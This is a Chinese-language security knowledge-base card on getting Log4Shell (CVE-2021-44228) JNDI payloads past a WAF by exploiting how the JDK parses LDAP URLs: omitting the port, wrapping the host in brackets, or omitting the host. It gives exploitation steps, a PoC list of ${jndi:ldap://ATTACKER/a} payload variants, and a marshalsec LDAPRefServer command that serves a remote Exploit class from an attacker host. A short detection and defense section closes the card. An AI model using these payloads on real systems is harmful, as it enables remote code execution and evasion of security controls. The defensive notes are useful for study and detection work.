---
id: web-java-deserialization-jndi-log4shell-ldap-url-parse-waf-bypass
title: Log4Shell WAF 绕过：利用 JNDI LDAP URL 解析差异省略端口/中括号包裹/省略 host，默认回落 389 逃过 ip:port 与主机名规则
type: scenario
domain: web
path: web/java/deserialization/jndi
technique: log4shell-ldap-url-parse-differential-waf-bypass
aliases:
- Log4j LDAP URL 绕过 WAF
- ldap 默认 389 绕过
- JNDI URL 省略端口
- ldap://[ip] 中括号绕过
- LdapURL LdapCtx 解析差异
- Log4Shell payload 变形
tags:
- java
- log4j2
- log4shell
- jndi
- ldap
- waf-bypass
- url-parsing
- rce
cve:
- CVE-2021-44228
severity: high
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
affected_versions: <= 2.14.1（原文标记）
verification:
  verified_by: verifier-V857
  verified_at: '2026-11-16T11:22:57+08:00'
  notes: 已对照原文与 11 张截图核对：LdapURL/Uri#parse/LdapCtx 兜底逻辑、ldap://[IP]/a 与 ldap://[IP]]/a 中括号包裹、ldap:/a 回落 localhost:389、图10/11 弹计算器均一致；cve 沿用 CVE-2021-44228、affected_versions <=2.14.1 为原文标记，正确。修正原文自身矛盾：ldap:IP/a、ldap:IP:/a 不含 // 时 host=null 实际回落 localhost:389，不会到达该 IP，已在原理/PoC 标注（实测图为 ldap://IP/a）。未验证点：未复跑 marshalsec LDAPReferServer，依赖 JDK 远程 codebase 条件；rc1 URI 异常绕过由既有卡覆盖未重复建卡，成立
---

## 一句话结论

Log4Shell 的 JNDI LDAP URL 可以不写端口、用中括号包裹 IP 或干脆不写 host，JNDI 的 LdapURL/LdapCtx 解析会把这些形式回落成「host:389」或 `localhost:389` 并正常发起 LDAP 请求；WAF 只按 `ip:port` 或完整主机名匹配时，这些变形可绕过检测，攻击者只需让 LDAP 服务监听默认 389。

## 原理

- **JNDI 的 URL 解析链**：`InitialContext.lookup(name)` 进入 `com.sun.jndi.url.ldap.LdapURLContextFactory#getUsingURLIgnoreRootDN`，用 `LdapURL` 解析后 `new LdapCtx("", host, port, ...)` 建立连接。`LdapURL.parse` 中，只有 scheme 后紧跟 `//` 才进入 host/port 解析；否则 host=null、port=-1。
- **LdapCtx 的兜底逻辑**：`LdapCtx` 构造函数中 `hostname = (host 非空) ? host : "localhost"`，`port_number = (port > 0) ? port : (useSsl ? 636 : 389)`。因此省略端口或解析失败时统一回落 389（ldaps 为 636）。
- **省略端口**：`ldap://IP/a` 不写端口，按上述逻辑使用 389；作者用 marshalsec 在 0.0.0.0:389 监听并实测弹出计算器（图 10 即 `ldap://IP/a`）。原文另列出 `ldap:IP/a`、`ldap:IP:/a` 两种不出现 `//` 的写法并称回落 389，但按原文 2.1 引用的 `Uri#parse` 源码，没有 `//` 时 `hasAuthority=false`、host=null，实际会连 `localhost:389`（与 `ldap:/a` 相同）而不会到达该 IP，这两条写法与原文自身的源码分析矛盾，应理解为 `ldap://IP/a`、`ldap://IP:/a`（带 `//`、省略端口）之误。
- **中括号包裹**：`LdapURL.parse` 对 `://` 后的 `[` 会取到 `]` 为止作为 host（允许其后紧跟 `]` 的边界写法），`LdapCtx` 再剥掉首尾 `[]`。于是 `ldap://[IP]/a`、`ldap://[IP]]/a` 都会被解析为 IP 并使用 389，绕过对裸 IP 字符串的匹配。
- **省略 host**：`ldap:/a` 不含 `://`，host=null、port=-1，LdapCtx 回落为 `localhost:389`；实际请求目标本机的 389，需要目标本机已有 LDAP 服务（作者在目标上起 LDAP 389 + HTTP 8090 实测成功），实战价值有限，但在 SSRF/JNDI 组合场景可作为探测本机服务的变体。
- 这些变形的共性是「java.net.URI / JNDI LdapURL / LdapCtx 各层解析语义不一致」：安全设备按 URL 表象匹配，实际连接由 JNDI 内部的宽松解析决定，从而形成 WAF 与真实行为之间的差异。

## 触发条件

- 目标存在 Log4j2 Lookup 注入（经典 2.0-beta9 至 2.14.1，或开启 lookups 的修复版本），且可控输入进入日志。
- WAF 规则针对 `ip:port` 形态、裸 IP 或完整主机名做匹配，而非拒绝 `${jndi:` 与任意 LDAP 出站。
- 攻击者 LDAP 服务监听默认 389（省略端口/中括号形态），或目标本机 389 有 LDAP（省略 host 形态）。
- 目标可出站访问攻击者 LDAP 服务，且下游远程类加载/本地工厂链可用。

## 利用步骤

1. 搭建 LDAP reference 服务并把服务端口设为 389（marshalsec `LDAPRefServer` 等）。
2. 按 WAF 规则选择变形：只匹配 `ip:port` 时用 `${jndi:ldap://ATTACKER/a}`（省略端口）；匹配裸 IP 时用 `${jndi:ldap://[ATTACKER]/a}` 或 `${jndi:ldap://[ATTACKER]]/a}`；需要探测目标本机 LDAP 时用 `${jndi:ldap:/a}`。
3. 将变形 payload 提交到会被记录的位置（参数、Header、Cookie、UA 等），观察 LDAP 连接与类加载。
4. 成功后按目标 JDK 选择远程 codebase 或本地工厂/二次反序列化链执行命令。

## PoC

```text
${jndi:ldap://ATTACKER/a}          # 省略端口，默认 389（作者实测）
${jndi:ldap://ATTACKER:/a}         # 带 // 省略端口，同样回落 389（原文写作 ldap:ATTACKER:/a，按源码应带 //）
${jndi:ldap:ATTACKER/a}            # 不出现 //：hasAuthority=false、host=null，实际回落 localhost:389，不会到达 ATTACKER（原文称回落 389 有误）
${jndi:ldap://[ATTACKER]/a}        # 中括号包裹 IP（源码推导）
${jndi:ldap://[ATTACKER]]/a}       # 允许 ] 后继续跟字符的边界写法
${jndi:ldap:/a}                    # 省略 host，回落 localhost:389（需目标本机 LDAP）
```

```bash
# 攻击侧：LDAP 服务监听默认 389
java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer "http://ATTACKER:8080/#Exploit" 389
```

## 变体与关联

- 与 [[web-java-deserialization-jndi-log4shell-lookup-obfuscation-bypass]] 的区别：该卡用嵌套 Lookup（lower/env/date）拆分关键字，本卡利用的是 JNDI LDAP URL 的解析差异，不改写 `jndi:ldap` 关键字。
- 与 [[web-java-deserialization-jndi-log4j2-rc1-lookups-urisyntaxexception-bypass]] 的区别：该卡用空格让 `new URI` 抛异常跳过 JndiManager 白名单，本卡是针对 WAF 的 URL 形态变形，适用于原始 Log4Shell 版本。
- 关联：省略端口/默认 389 的思路也适用于其他把用户输入传给 LDAP URL 解析的 JNDI 注入场景；中括号写法依赖 JDK 的 LdapURL/LdapCtx 实现。
- 边界：WAF 直接拒绝 `${` 或进行完整 JNDI 解析时上述变形无效；LDAP 服务若不在 389，省略端口的写法会连接失败；省略 host 需要目标本机 389 服务。

## 检测与防御

- 检测：日志/请求中出现 `${jndi:ldap:` 及其变体（含 `ldap://[`、`ldap:` 后无 `//`、`ldap:/`）；应用进程向攻击者地址 389/636 发起 LDAP 连接；异常 Xlint/URI 解析告警与随后 JNDI 查询。
- 防御：升级 Log4j2 至 2.17.1+ / 移除 Lookup；禁止或限制应用出站 LDAP/RMI；WAF 不能只匹配 `ip:port`，应拦截 `${jndi:` 全族并解析规范化后比对；对日志输入做 `${` 转义。
- 加固：JDK 保持 trustURLCodebase=false；限制出站 389/636 与非业务 LDAP 流量。
